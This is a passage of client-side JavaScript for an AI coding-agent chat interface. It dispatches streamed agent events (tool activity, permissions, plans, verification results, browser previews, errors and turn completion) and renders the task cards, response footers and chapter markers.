            const mode = ['edit_file', 'write_file', 'multi_edit', 'apply_patch', 'delete_file'].includes(ev.name) ? 'edit' : 'read';
            const entry = v.activeFiles.get(rel) || { mode, ids: new Set() };
            if (mode === 'edit') entry.mode = 'edit';
            entry.ids.add(ev.id);
            v.activeFiles.set(rel, entry);
            v.recentFiles.set(rel, { mode: entry.mode, at: Date.now() });
            if (v.recentFiles.size > 5) {
              const oldest = v.recentFiles.keys().next().value;
              v.recentFiles.delete(oldest);
            }
            if (cur) Panels.refreshTreeMarks({ expand: true });
          }
        }
      }
      if (cur) {
        if (ev.name === 'browser') Panels.switchTab('browser', { auto: true });
        else if ($('#browserBody').hidden || (!v.browserFrame?.data && !v.previewStatus)) {
          if (isShellTool(ev.name) || ev.name === 'start_process') Panels.switchTab('terminal', { auto: true });
          else if (['edit_file', 'write_file', 'multi_edit', 'apply_patch'].includes(ev.name)) Panels.switchTab('changes', { auto: true });
        }
      }
      {
        const what = String(ev.summary || '').replace(/\s+/g, ' ').slice(0, 60);
        setWorking(v, true, isShellTool(ev.name) ? (what ? `Running ${what}` : 'Running a command') : ev.mcp ? 'Calling MCP tool' : ev.name === 'task' ? (what ? `Sub-agent: ${what}` : 'Sub-agent working') : what ? `${toolInfo(ev.name)[0]} ${what}` : toolInfo(ev.name)[0]);
      }
      break;
    }
    case 'sub-step': {
      v.tools.get(ev.id)?.addStep(ev.line);
      if (ev.file && typeof ev.file === 'string') {
        const root = (S.project || '').replace(/\\/g, '/').replace(/\/+$/, '');
        let rel = ev.file.replace(/\\/g, '/').replace(/^\.\//, '').replace(/\/+$/, '');
        if (root && rel.toLowerCase().startsWith(root.toLowerCase() + '/')) rel = rel.slice(root.length + 1);
        if (rel && rel !== '.') {
          v.recentFiles = v.recentFiles || new Map();
          v.recentFiles.set(rel, { mode: ev.mode === 'edit' ? 'edit' : 'read', at: Date.now() });
          if (v.recentFiles.size > 5) v.recentFiles.delete(v.recentFiles.keys().next().value);
          if (cur) Panels.refreshTreeMarks({ expand: true });
        }
      }
      break;
    }
    case 'tool-running': v.tools.get(ev.id)?.setStatus('running'); break;
    case 'tool-output': v.tools.get(ev.id)?.appendOutput(ev.chunk); break;
    case 'tool-end': {
      if (ev.step) {
        (v.activity ||= []).push(ev.step);
        if (v.activity.length > 200) v.activity.shift();
        if (cur) {
          Panels.renderToolActivity();
          if (!ev.step.ok) { Panels.renderProblemEvidence(); renderVerificationStatus(v); }
        }
      }
      const c = v.tools.get(ev.id);
      v.waiting.delete(ev.id);
      if (c?.name === 'browser') {
        const entry = v.browserSteps?.findLast((step) => step.id === ev.id);
        if (entry) {
          entry.state = ev.denied ? 'blocked' : ev.ok ? 'completed' : 'failed';
          if (cur) { renderPreviewStatus(v); renderBrowserActivity(v); }
        }
      }
      if (v.activeFiles?.size) {
        let removed = false;
        for (const [p, entry] of v.activeFiles) {
          if (entry.ids.delete(ev.id) && !entry.ids.size) {
            v.activeFiles.delete(p);
            removed = true;
          }
        }
        if (cur && removed) Panels.refreshTreeMarks();
      }
      if (!c) break;
      removePendingPrompt(v, ev.id);
      const toolStatus = ev.denied ? 'denied' : ev.ok ? 'done' : 'error';
      c.setStatus(toolStatus);
      c.setDuration(ev.step?.durationMs);
      if (ev.diff && ev.ok) {
        v.turnVerification = null;
        if (ev.diff.path) v.turnChangedPaths?.add(ev.diff.path);
      }
      if (isShellTool(c.name) || ['start_process', 'apply_patch'].includes(c.name)) v.turnVerification = null;
      if (c.name === 'verify_build' && ev.output) v.turnVerification = { card: c, status: toolStatus };
      if (c.name === 'task') { if (ev.ok) c.setReport(ev.output); else c.setOutput(ev.output); }
      else if (ev.diff && ev.ok) { c.body.querySelectorAll('.tool-out:not(.cmd)').forEach((x) => x.remove()); const note = (ev.output.match(/Diagnostics:[\s\S]*/) || [])[0]; if (note) c.setOutput(note); }
      else c.setOutput(ev.output);
      if (Array.isArray(ev.sources)) { c.setSources(ev.sources); v.turnSources?.push(...ev.sources); }
      if (ev.images) c.setImages(ev.images);
      if (ev.screenshotLabel) rememberScreenshot(v, ev.screenshotLabel, ev.images?.[0]?.source, ev.screenshotComparisonId);
      if (ev.diff && ev.ok) Editor.reloadFile(ev.diff.path);
      if (ev.checkpointId && ev.ok && typeof api?.checkpointsRestore === 'function') {
        const undoBtn = h('button', 'btn ghost sm tool-cp-undo');
        undoBtn.textContent = 'Undo edit';
        undoBtn.title = 'Restore file to pre-action checkpoint';
        undoBtn.onclick = async (e) => {
          e.stopPropagation();
          undoBtn.disabled = true;
          try {
            const res = await api.checkpointsRestore(v.id, S.project, ev.checkpointId);
            if (res?.ok) {
              toast(`Checkpoint restored (${res.rel})`);
              if (res.rel) Editor.reloadFile?.(res.rel);
              undoBtn.textContent = 'Restored';
            }
          } catch (err) {
            toast(`Restore failed: ${err.message || err}`);
            undoBtn.disabled = false;
          }
        };
        c.el.querySelector('.tool-head')?.appendChild(undoBtn);
      }
      if (ev.ok && ['write_file', 'edit_file', 'multi_edit', 'apply_patch', 'generate_wiki'].includes(c.name)) {
        const docPath = ev.diff?.path || c.el?.dataset?.path;
        if (docPath && /\.(md|markdown|mdx)$/i.test(docPath)) {
          renderDocArtifact(v, {
            path: docPath,
            isNew: !!ev.diff?.isNew,
            added: ev.diff?.added || 0,
            removed: ev.diff?.removed || 0,
          });
        }
      }
      c.collapse(ev.ok);
      Panels.markSession(v);
      if (cur) {
        renderMissionBar(v);
        if (['read_file', 'write_file', 'edit_file', 'multi_edit'].includes(c.name) && $('#mapBody') && !$('#mapBody').hidden) Panels.renderMap?.();
      }
      break;
    }
    case 'permission': showPermission(v, ev); break;
    case 'question': showQuestion(v, ev); break;
    case 'todos': {
      const follows = (v.data.todos || []).some(isUserFollowUp) || ev.todos.some(isUserFollowUp);
      v.data.todos = ev.todos;
      renderTaskCard(v);
      if (follows && v.data.plan) renderPlanArtifact(v, v.data.plan);
      if (cur) { Panels.renderPlan(); renderMissionBar(v); }
      break;
    }
    case 'plan-updated': {
      v.data.plan = ev.plan;
      renderPlanArtifact(v, ev.plan);
      if (cur) { Panels.renderPlan(); renderMissionBar(v); renderVerificationStatus(v); }
      break;
    }
    case 'predict-ready': {
      if (ev.prediction) renderGhostPrediction(v, ev.prediction);
      break;
    }
    case 'chapter': {
      place(v, chapterEl(ev.id, ev.title, ev.summary));
      v.group = null;
      if (cur) renderToc(v);
      break;
    }
    case 'preview-status': {
      if (['building', 'updating'].includes(ev.state) && v.previewStatus?.state !== ev.state) {
        v._userHidPreviewStage = false;
      }
      v.previewStatus = ev;
      if (Array.isArray(ev.pages) && ev.pages.length) v.previewPages = ev.pages;
      if (cur) {
        ensureBrowserStageOpen(v, { previewPopup: ['building', 'updating', 'live'].includes(ev.state) });
        renderBrowserPane(v, true);
      }
      break;
    }
    case 'browser-frame': {
      v.browserFrame = ev;
      if (Array.isArray(ev.pages) && ev.pages.length) v.previewPages = ev.pages;
      if (ev.livePreview) {
        v.previewStatus = { state: 'live', file: ev.file, url: ev.url, at: ev.at };
        v._animateNextFrame = true;
      } else {
        v.previewStatus = null;
      }
      if (ev.livePreview || v.browserAction?.state !== 'running') {
        recordBrowserActivity(v, { step: ev.step, url: ev.url });
      }
      if (cur) {
        ensureBrowserStageOpen(v, { previewPopup: !!ev.livePreview });
        renderBrowserPane(v, true);
      }
      break;
    }
    case 'wrap-up': {
      v.el.querySelectorAll('.wrapup button').forEach((b) => { b.disabled = true; });
      v.pendingWrapUp = { recap: ev.recap, ask: ev.ask, options: ev.options };
      break;
    }
    case 'changes': {
      v.data.changes = ev.changes;
      if (ev.path) { v.turnChangedPaths?.add(ev.path); v.turnVerification = null; }
      if (cur) { Panels.renderChanges(); Panels.refreshTreeMarks(); Panels.refreshTreeSoon?.(); Panels.refreshGitSoon(); renderMissionBar(v); if ($('#mapBody') && !$('#mapBody').hidden) Panels.renderMap?.(); }
      if (S.lens === 'mission') Panels.renderMissionDeck?.();
      break;
    }
    case 'requirements': v.data.requirements = ev.requirements; if (cur) { Panels.renderPlan(); renderMissionBar(v); } break;
    case 'verification': {
      v.data.verificationChecks = ev.checks;
      v.data.unresolvedIssues = ev.issues;
      for (const id of ev.recovered || []) {
        const original = v.tools.get(id);
        original?.el.classList.add('recovered');
        if (v.data.toolMeta?.[id]) v.data.toolMeta[id].recovered = true;
      }
      if (cur) { renderVerificationStatus(v); Panels.renderToolActivity(); Panels.renderProblemEvidence(); }
      break;
    }
    case 'verify-scorecard': {
      const card = h('div', 'verify-pill');
      const rt = h('button', `verify-pill-item ${ev.redTeamFindings ? 'warn' : 'ok'}`, `Security Check: ${ev.redTeamScore ?? 100}/100`);
      rt.type = 'button'; rt.title = 'Inspect problems & security checks';
      rt.onclick = () => Panels.switchTab?.('problems');
      const ct = h('button', `verify-pill-item ${ev.contractViolations ? 'warn' : 'ok'}`, ev.contractViolations ? `Contracts: ${ev.contractViolations} issue(s)` : 'Contracts: Clean');
      ct.type = 'button'; ct.title = 'Inspect problems & contracts';
      ct.onclick = () => Panels.switchTab?.('problems');
      const tm = h('button', 'verify-pill-item', `Saved ${ev.changedCount || 0} file(s)`);
      tm.type = 'button'; tm.title = 'View changed files';
      tm.onclick = () => Panels.switchTab?.('changes');
      card.append(rt, ct, tm);
      if (ev.criticModel || ev.criticMode === 'unavailable' || ev.gateVerdict === 'unavailable') {
        const isUnavail = !ev.criticModel || ev.criticMode === 'unavailable' || ev.gateVerdict === 'unavailable';
        const label = isUnavail
          ? 'Independent check unavailable'
          : (ev.criticMode === 'same-family' ? `Checked by ${ev.criticModel} (same-family)` : `Checked by ${ev.criticModel}`);
        const gk = h('span', `verify-pill-item ${isUnavail ? 'warn' : 'ok'}`, label);
        card.append(gk);
      }
      place(v, card);
      autoScroll(v);
      break;
    }
    case 'gate-verdict': {
      if (ev.escalated) {
        const box = h('div', 'gate-escalation-card');
        box.innerHTML = `<div class="ge-head"><strong>Cross-Model Gate Escalation</strong></div>`
          + `<div class="ge-cols"><div class="ge-col"><div class="ge-lbl">Worker</div><div class="ge-val"></div></div>`
          + `<div class="ge-col"><div class="ge-lbl">Critic</div><div class="ge-val"></div></div></div>`;
        const cols = box.querySelectorAll('.ge-val');
        if (cols[0]) cols[0].textContent = ev.workerClaim || ev.workerModel || '';
        if (cols[1]) cols[1].textContent = ev.criticFindings || ev.criticModel || '';
        place(v, box);
        autoScroll(v);
      }
      break;
    }
    case 'usage':
      v.data.usage = ev.usage;
      if (cur) {
        Panels.renderUsage();
        updateCtx();
        Panels.renderStatus();
        if (document.body.classList.contains('details-open') && !$('#planBody').hidden) Panels.renderPlan();
      }
      break;
    case 'notice': {
      if (ev.planBlocked) break;
      const msg = String(ev.message || '');
      if (/^(Verification guard|Completion guard|Evidence check|Completion audit|Cross-file guard|Web contract guard|UI check|Loop guard|Debugging|Milestone checkpoint|Milestone commit):|^The same check failed twice:|^A tool call arrived malformed|^Output limit reached|^Context compaction failed/i.test(msg)) break;
      const key = /(?:switching to|falling back to)\s+\S+/i.test(msg)
        ? 'switch-notice'
        : `notice:${msg.replace(/\d+/g, '#')}`;
      upsertNotice(v, key, 'info', msg);
      break;
    }
    case 'model-request': {
      v.activeModelRequests ||= new Map();
      if (ev.phase === 'ended') {
        v.activeModelRequests.delete(ev.id);
        if (ev.activity === 'Response' || !v.lastModelRequest) v.lastModelRequest = ev;
      } else {
        v.activeModelRequests.set(ev.id, ev);
      }
      if (cur) Panels.renderStatus();
      break;
    }
    case 'model-switched': v.data.model = ev.model; if (cur) { $('#modelSel').value = ev.model; syncPills(); } toast(`Switched to ${ev.model}`); break;
    case 'steer-queued': {
      if (!ev.taskId || ev.quiet) break;
      const existing = v.el.querySelector(`.msg-user[data-task="${CSS.escape(ev.taskId)}"]`);
      const tag = existing?.querySelector('.tag') || $('.msg-user:not([data-task]) .tag.steer:not(.done)', v.el);
      if (tag && !tag.classList.contains('done')) {
        tag.closest('.msg-user').dataset.task = ev.taskId;
        tag.classList.add('steer');
        tag.setAttribute('role', 'status');
        tag.innerHTML = icon('zap', 'xs') + 'Waiting for the next agent step';
      }
      break;
    }
    case 'permission-expired': {
      // The agent no longer waits on this prompt (stopped, timed out, or answered by a typed message):
      // a card left on screen would take clicks that do nothing.
      const item = (v.pendingPrompts || []).find((x) => x.reqId === ev.reqId);
      const toolId = ev.toolId || item?.toolId;
      if (toolId) { removePendingPrompt(v, toolId); v.waiting.delete(toolId); Panels.markSession(v); }
      $$('.bg-approval').forEach((c) => { if (c.dataset.reqId === ev.reqId) c.remove(); });
      if (ev.reason === 'timeout' && item) place(v, h('div', 'notice', 'Approval expired. The action can be requested again if still needed.'));
      break;
    }
    case 'steer-delivered':
    case 'steer-returned':
    case 'steer-resend': {
      for (const id of ev.taskIds || []) {
        if (!id) continue;
        const tag = v.el.querySelector(`.msg-user[data-task="${CSS.escape(id)}"] .tag.steer`);
        if (tag) applySteerStatus(tag, ev.type);
        else {
          const early = v.earlySteerStatus ||= new Map();
          early.set(id, ev.type);
          if (early.size > 50) early.delete(early.keys().next().value);
        }
      }
      if (ev.type === 'steer-returned') {
        if (cur) { const t = $('#input'); t.value = (t.value.trim() ? t.value.trim() + '\n\n' : '') + ev.text; autosize(); updateComposer(); t.focus(); }
        toast(ev.error ? 'Your message could not be sent: it is back in the box' : 'Stopped before the agent read your message: it is back in the box');
      }
      break;
    }
    case 'queue-updated': {
      const u = ev.steeredTask && v.el.querySelector(`.msg-user[data-task="${CSS.escape(ev.steeredTask)}"]`);
      u?.querySelector('.send-now')?.remove();
      renderQueue();
      break;
    }
    case 'inline-start': {
      const replies = v.data.inlineExchanges ||= [];
      if (!replies.some((reply) => reply.replyId === ev.replyId)) {
        replies.push({ replyId: ev.replyId, prompt: ev.prompt, images: ev.images, turnIndex: ev.turnIndex, messageOffset: ev.messageOffset });
      }
      (v.activeInlineIds ||= new Set()).add(ev.replyId);
      if (!v.inlineReplies) v.inlineReplies = new Map();
      let entry = v.inlineReplies.get(ev.replyId);
      if (!entry) {
        entry = createInlineReply(ev.prompt, ev.images || []);
        const { wrap } = entry;
        wrap.dataset.inlineId = ev.replyId;
        const user = ev.queuedTaskId && v.el.querySelector(`.msg-user[data-task="${CSS.escape(ev.queuedTaskId)}"]`);
        const tag = user?.querySelector('.tag');
        if (user) {
          if (tag) { tag.setAttribute('role', 'status'); tag.textContent = 'Answering now'; }
          user.after(wrap);
        } else {
          appendUser(v, ev.prompt, null, ev.images || []);
          place(v, wrap);
        }
        entry.tag = tag;
        v.inlineReplies.set(ev.replyId, entry);
      }
      break;
    }
    case 'inline-delta': {
      const entry = v.inlineReplies?.get(ev.replyId);
      if (!entry) break;
      entry.text += ev.text || '';
      paintResponse(v, entry.md, entry.text);
      break;
    }
    case 'inline-done': {
      v.activeInlineIds?.delete(ev.replyId);
      const savedReply = v.data.inlineExchanges?.find((reply) => reply.replyId === ev.replyId);
      if (savedReply) Object.assign(savedReply, { text: ev.text, error: ev.error, partial: ev.partial });
      const entry = v.inlineReplies?.get(ev.replyId);
      if (!entry) break;
      v.inlineReplies.delete(ev.replyId);
      if (cur) announceChat(ev.error ? 'Quick reply failed.' : 'Quick reply ready.');
      if (ev.error) {
        showInlineReplyError(v, entry, ev.error, ev.partial || entry.text);
      } else {
        entry.tag?.remove();
        paintResponse(v, entry.md, ev.text, true);
      }
      if (ev.saveError) place(v, noticeEl('alert', ev.saveError));
      if (v.busy) {
        if (v.taskCard?.isConnected) place(v, v.taskCard);
        setWorking(v, true, v.workLabel || 'Working');
      }
      autoScroll(v);
      break;
    }
    case 'compact-start': setWorking(v, true, 'Compacting context'); break;
    case 'compacted': {
      v.data.usage = ev.usage || v.data.usage;
      if (cur) { updateCtx(); Panels.renderUsage(); }
      break;
    }
    case 'proc': Panels.onProc(v, ev); break;
    case 'error': {
      // Keep the reason (first line, short) so the status strip can say what went wrong.
      v.lastError = String(ev.message || '').split('\n')[0].trim().slice(0, 140) || 'The last reply ended with an error';
      if (cur) Panels.renderStatus();
      const e = h('div', 'err-card');
      e.setAttribute('role', 'status');
      const row = h('div', 'err-card-row');
      row.innerHTML = icon('alert');
      row.append(h('span', 'grow err-summary', friendlyErrorSummary(ev.message)));
      const detailsBtn = h('button', 'ui-text-btn err-details-btn', 'Show details');
      detailsBtn.type = 'button';
      detailsBtn.setAttribute('aria-expanded', 'false');
      const rawPre = h('pre', 'err-raw t-mono', ev.message || '');
      rawPre.hidden = true;
      detailsBtn.onclick = () => {
        rawPre.hidden = !rawPre.hidden;
        detailsBtn.setAttribute('aria-expanded', String(!rawPre.hidden));
        detailsBtn.textContent = rawPre.hidden ? 'Show details' : 'Hide details';
      };
      row.appendChild(detailsBtn);
      const prompt = v.turnPrompts?.get(v.lastTurnIndex);
      if (prompt) {
        const retry = h('button', 'ui-text-btn', 'Restore draft');
        retry.type = 'button'; retry.onclick = () => restoreComposerPrompt(v, prompt);
        row.appendChild(retry);
      }
      if (ev.action === 'ollama-download') { const b = h('button', 'btn sm primary'); b.innerHTML = icon('download', 'xs') + 'Download a free local model'; b.onclick = () => Panels.openSettings('models'); row.appendChild(b); }
      else if (ev.needsKey) { const b = h('button', 'btn sm', 'Open settings'); b.onclick = () => Panels.openSettings('providers'); row.appendChild(b); }
      e.append(row, rawPre);
      place(v, e);
      break;
    }
    case 'done': {
      if (!ev.quiet && v.activityTurnIndex >= 0 && v.activity.length) {
        v.activityTurns.set(v.activityTurnIndex, v.activity.slice());
        if (cur) Panels.renderToolActivity();
      }
      if (Array.isArray(ev.proof)) {
        v.proof = ev.proof;
        if (cur) { Panels.renderProof(false); Panels.renderProblemEvidence(); }
      }
      v.busy = false;
      v.turnEndedAt = Date.now();
      v.lastAborted = !!ev.aborted;
      for (const entry of v.browserSteps || []) {
        if (entry.state === 'running') entry.state = ev.aborted ? 'stopped' : 'incomplete';
      }
      if (cur) renderBrowserActivity(v);
      setWorking(v, false);
      for (const el of v.el.querySelectorAll('.md.is-streaming')) {
        if (el.closest('.inline-reply')) continue;
        const tw = responsePaints.get(el);
        if (tw && !tw.streamEnded) paintResponse(v, el, tw.buffer || '', true);
      }
      for (const el of v.el.querySelectorAll('.thinking.is-live')) el.classList.remove('is-live');
      renderTaskCard(v);
      // Finished while you were looking at another session: mark it unread in the sidebar.
      if (S.current !== v.id) (S.unread ||= new Set()).add(v.id);
      v.waiting.clear();
      appendTurnScreenshots(v);
      if (!ev.quiet) {
        const spent = v.data.usage.cost - v.turnStartCost;
        const secs = v.started ? Math.round((Date.now() - v.started) / 1000) : 0;
        const f = turnFooterMetrics({ seconds: secs, cost: spent, context: v.data.usage.context, costUnknown: v.data.usage.costUnknown });
        const responseParts = (v.turnAnswerElements || []).filter((element) => element.classList.contains('chat-answer'))
          .map((md) => responsePaints.get(md)?.buffer ?? responsePaints.get(md)?.text ?? renderedMarkdown.get(md) ?? '').filter((text) => text.trim());
        const lastTurn = v.lastTurnIndex ?? v.data.turns.length - 1;
        v.holdTail = !!v.el.querySelector('.md.is-streaming:not(.inline-reply .md)');
        if (ev.emptyResponse) place(v, emptyResponseEl(v, v.turnPrompts?.get(lastTurn)));
        if (!ev.aborted) turnEvidenceChips(v, {
          changes: v.turnChangedPaths?.size || 0,
          browser: !!v.browserFrame?.data && !v.browserFrame.errorPage,
          steps: v.activity,
          turnIndex: lastTurn,
        });
        if (ev.aborted && v.turnChangedPaths?.size) {
          const review = h('button', 'btn-review-solid', 'Review changes');
          review.onclick = () => openSessionChanges(v);
          f.appendChild(review);
        }
        place(v, responseFooter(v, lastTurn, responseParts, f, v.turnSources));
        if (cur) announceChat(ev.aborted ? 'Task stopped.' : v.lastError ? 'The response ended with an error.' : 'DROPs responded.');
        // The next-step box goes last, after the answer and its footer (skip when stopped by user).
        if (ev.aborted && v.taskCard) { v.taskCard.remove(); v.taskCard = null; }
        if (!ev.aborted && v.pendingWrapUp) { place(v, wrapUpCard(v, v.pendingWrapUp, true)); }
        if (v.holdTail) {
          v.holdTail = false;
          clearTimeout(v.tailTimer);
          v.tailTimer = setTimeout(() => { for (const el of v.el.querySelectorAll('.turn-tail-pending')) el.classList.remove('turn-tail-pending'); }, 15000);
          revealTurnTail(v);
        }
        v.pendingWrapUp = null;
        v.started = null;
        maybePlanCta(v);
        if (!ev.aborted && S.bitPending?.project === S.project && S.bitPending?.sessionId === v.id && !S.bit?.installed) {
          Panels.activateOrCheckBit?.({ fromArmed: true });
        }
        if (!ev.aborted) {
          const answer = (v.turnAnswerElements || []).filter((element) => element.classList.contains('chat-answer') && element.textContent.trim()).at(-1);
          const bn = S.settings.uiLanguage === 'bn';
          const status = v.lastError
            ? (bn ? 'কাজটি শেষ করতে পারেনি।' : 'The task ended with an error.')
            : ev.emptyResponse
              ? (bn ? 'কোনো উত্তর পাওয়া যায়নি।' : 'No reply was received.')
              : (bn ? 'DROPs উত্তর দিয়েছে।' : 'DROPs responded.');
          notifyDesktop(v.data.title, v.lastError ? status : answer?.textContent.trim() || status, v.id, true, true);
        }
      }
      Panels.markSession(v);
      Panels.renderSessions();
      if (cur) { updateComposer(); Panels.renderStatus(); Panels.refreshGitSoon(); Panels.renderPlan(); renderMissionBar(v); renderVerificationStatus(v); updateFloatIsland(); }
      if (S.lens === 'mission') Panels.renderMissionDeck?.();
      break;
    }
  }
}

function announceChat(message) {
  const status = $('#chatAnnouncement');
  if (status) status.replaceChildren(document.createTextNode(message));
}

function turnFooterMetrics(metrics) {
  const footer = h('div', 'turn-footer');
  if (!metrics) return footer;
  if (metrics.seconds > 0) footer.appendChild(h('span', 'tf-pill', `${metrics.seconds}s`));
  if (!metrics.costUnknown || metrics.cost) footer.appendChild(h('span', 'tf-pill', fmtCost(metrics.cost)));
  if (Number.isFinite(metrics.context)) footer.appendChild(h('span', 'tf-pill', `${fmtTok(metrics.context)} context`));
  return footer;
}

function responseFooter(v, turnIndex, parts, footer = h('div', 'turn-footer'), sources = []) {
  const links = h('ul', 'chat-source-links');
  const seen = new Set();
  for (const source of sources) {
    let url;
    try { url = new URL(String(source?.url || '')); } catch { continue; }
    if (!['https:', 'http:'].includes(url.protocol) || url.username || url.password || seen.has(url.href)) continue;
    seen.add(url.href);
    const li = h('li');
    const link = h('a', '', String(source.title || url.hostname));
    link.href = url.href; link.target = '_blank'; link.rel = 'noopener noreferrer';
    li.appendChild(link); links.appendChild(li);
    if (seen.size === 12) break;
  }
  if (links.childElementCount) {
    const details = h('details', 'chat-response-sources');
    details.append(h('summary', '', `Sources · ${links.childElementCount}`), links);
    footer.appendChild(details);
  }
  if (parts.length) {
    const copy = h('button', 'btn ghost sm');
    copy.type = 'button'; copy.title = 'Copy response';
    copy.innerHTML = icon('copy', 'xs') + 'Copy';
    copy.onclick = async () => {
      try { await navigator.clipboard.writeText(parts.join('\n\n')); }
      catch { toast('Could not copy this response.'); return; }
      copy.innerHTML = icon('check', 'xs') + 'Copied';
      setTimeout(() => { copy.innerHTML = icon('copy', 'xs') + 'Copy'; }, 1400);
    };
    footer.appendChild(copy);
  }
  if (turnIndex >= 0) {
    const retry = h('button', 'btn ghost sm', 'Retry');
    retry.type = 'button';
    retry.title = 'Send this prompt and its attachments again as a new turn';
    retry.onclick = () => retryTurn(v, turnIndex);
    const undo = h('button', 'btn ghost sm', 'Undo to checkpoint');
    undo.type = 'button'; undo.onclick = () => rewind(v, turnIndex);
    footer.append(retry, undo);
  }
  const fork = h('button', 'btn ghost sm');
  fork.type = 'button'; fork.innerHTML = icon('branch', 'xs') + 'Fork';
  fork.title = 'Start a new session with this conversation';
  fork.onclick = () => forkSession(v);
  footer.appendChild(fork);
  return footer;
}

/** The next-step box: recap, optional question, answer buttons (a click sends the answer). */
function wrapUpCard(v, box, live) {
  const card = h('div', 'wrapup');
  card.setAttribute('role', 'group'); card.setAttribute('aria-label', 'Next step');
  if (box.recap) card.appendChild(h('div', 'wu-recap t-summary', box.recap));
  if (box.ask) card.appendChild(h('div', 'wu-ask', box.ask));
  if (box.options?.length) {
    const nextWrap = h('div', 'next-wrap');
    nextWrap.appendChild(h('div', 'next-label', 'NEXT'));
    box.options.slice(0, 3).forEach((o) => {
      const b = h('button', 'ui-text-btn next-line', o);
      b.type = 'button';
      b.disabled = !live;
      b.onclick = () => { nextWrap.querySelectorAll('button').forEach((x) => { x.disabled = true; }); b.classList.add('chosen'); doSend(v, o, []); };
      nextWrap.appendChild(b);
    });
    card.appendChild(nextWrap);
  }
  return card;
}

/** The task list under the latest message, updated live while the agent works. */
/** The task state mark: a dashed circle (to do), a spinning ring (now), a filled circle with a tick (done). */
function taskMark(status) {
  if (status === 'completed') return '<svg viewBox="0 0 16 16" width="16" height="16" aria-hidden="true"><circle cx="8" cy="8" r="7" class="tm-done"/><path d="M4.8 8.2l2.1 2.1 4.3-4.6" fill="none" class="tm-tick" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round"/></svg>';
  if (status === 'in_progress') {
    return '<svg class="tri-orbit" width="16" height="16" viewBox="0 0 24 24" aria-hidden="true"><circle class="ring" cx="12" cy="12" r="7.5"/><g class="spin-group"><circle class="d d1" cx="12" cy="4.5" r="1.9"/><circle class="d d2" cx="18.5" cy="15.75" r="1.9"/><circle class="d d3" cx="5.5" cy="15.75" r="1.9"/></g><circle class="merged" cx="12" cy="12" r="3.4"/></svg>';
  }
  return '<svg viewBox="0 0 16 16" width="16" height="16" aria-hidden="true"><circle cx="8" cy="8" r="6.5" fill="none" class="tm-todo" stroke-width="1.3" stroke-dasharray="2.6 2.4"/></svg>';
}
window.taskMark = taskMark;

function renderTaskCard(v) {
  const todos = v.data.todos || [];
  if (!todos.length) {
    v.taskCard?.remove();
    v.taskCard = null;
    return;
  }
  const done = todos.filter((t) => t.status === 'completed').length;
  const blocked = todos.filter((t) => t.status === 'blocked' || t.status === 'failed').length;
  const actionable = todos.some((t) => t.status === 'pending' || t.status === 'in_progress');
  const allDone = done === todos.length;
  const pct = todos.length ? Math.round((done / todos.length) * 100) : 0;
  if (!v.busy && allDone && !v.taskCard) return;
  if (!v.taskCard) v.taskCard = h('div', 'task-card-inline');
  const collapsed = !!v._taskCardCollapsed;
  const previousFollowUps = new Set([...v.taskCard.querySelectorAll('[data-follow-up]')].map((row) => row.dataset.followUp));
  v.taskCard.innerHTML = '';
  v.taskCard.classList.toggle('is-done', allDone);
  v.taskCard.classList.toggle('is-collapsed', collapsed);
  v.taskCard.setAttribute('aria-label', `Tasks: ${done} of ${todos.length} done`);
  const head = h('div', 'tci-head');
  const titleText = allDone ? 'Plan completed' : blocked ? `Tasks (${blocked} blocked)` : 'Execution plan';
  head.innerHTML = `<span class="tci-title">${esc(titleText)}</span><span class="tci-head-r"><span class="tci-count">${done}/${todos.length} · ${pct}%</span>${!v.busy && !allDone && actionable ? '<button type="button" class="btn sm primary tci-continue" title="Continue remaining tasks">Continue</button>' : ''}<button type="button" class="ui-icon-btn sm tci-toggle" title="${collapsed ? 'Expand plan' : 'Collapse plan'}" aria-expanded="${collapsed ? 'false' : 'true'}">${icon(collapsed ? 'chevronRight' : 'chevronDown', 'xs')}</button></span>`;
  const contBtn = $('.tci-continue', head);
  if (contBtn) {
    contBtn.onclick = () => {
      const inp = $('#input');
      if (inp) {
        inp.value = 'Continue and finish the remaining tasks in the execution plan.';
        send();
      }
    };
  }
  const togBtn = $('.tci-toggle', head);
  if (togBtn) {
    togBtn.onclick = () => {
      v._taskCardCollapsed = !v._taskCardCollapsed;
      renderTaskCard(v);
    };
  }
  const bar = h('div', 'tci-bar');
  const fill = document.createElement('i');
  fill.style.width = `${pct}%`;
  bar.appendChild(fill);
  v.taskCard.append(head, bar);
  if (!collapsed) {
    const list = h('div', 'tci-list');
    for (const t of todos) {
      const visualStatus = (t.status === 'in_progress' && !v.busy) ? 'pending'
        : (['completed', 'in_progress', 'pending', 'blocked', 'failed'].includes(t.status) ? t.status : 'pending');
      const r = h('div', 'tci-row ' + visualStatus);
      if (isUserFollowUp(t)) {
        r.dataset.followUp = t.id;
        if (v.busy && !previousFollowUps.has(t.id)) r.classList.add('tci-new-follow-up');
      }
      r.innerHTML = `<span class="tci-ic">${taskMark(visualStatus)}</span>`;
      const body = h('div', 'tci-body');
      const rawText = t.status === 'in_progress' && t.activeForm && !isUserFollowUp(t) ? t.activeForm : t.content;
      const main = h('span', 'tci-t', rawText);
      if (rawText && String(rawText).length > 80) main.title = String(rawText);
      body.appendChild(main);
      if (visualStatus === 'pending' && Array.isArray(t.dependsOn) && t.dependsOn.length) {
        body.appendChild(h('span', 'tci-meta', `after ${t.dependsOn.join(', ')}`));
      } else if (t.blocker) {
        body.appendChild(h('span', 'tci-meta err-text', `Blocked: ${t.blocker}`));
      } else if (visualStatus === 'completed' && t.evidence) {
        body.appendChild(h('span', 'tci-meta', String(t.evidence).slice(0, 72)));
      }
      r.appendChild(body);
      list.appendChild(r);
    }
    v.taskCard.appendChild(list);
  }
  if (v.busy) place(v, v.taskCard);
}

// ---------- chapters ----------
function chapterEl(id, title, summary) {
  const d = h('div', 'chapter-div');
  d.dataset.chapter = id || String(Date.now());
  d.innerHTML = '<span class="ch-line"></span><span class="ch-title"></span><span class="ch-line"></span>';
  d.querySelector('.ch-title').textContent = title;
  if (summary) d.title = summary;
  return d;
}
/** A floating table of contents for the current session's chapters; click to jump. */
let tocOutsideBound = false;
function renderToc(v) {
  const toc = $('#toc');
  if (!toc) return;
  const archived = (v?.historyPages || []).flatMap((page) => page.chapters.map((chapter) => ({
    title: chapter.title, virtual: true, element: () => {
      mountHistoryPage(v, page);
      return [...page.el.querySelectorAll('.chapter-div')].find((el) => el.dataset.chapter === chapter.id);
    },
  })));
  const chapters = v ? [...archived, ...[...v.el.querySelectorAll('.chapter-div')].filter((el) => !el.closest('.history-page'))
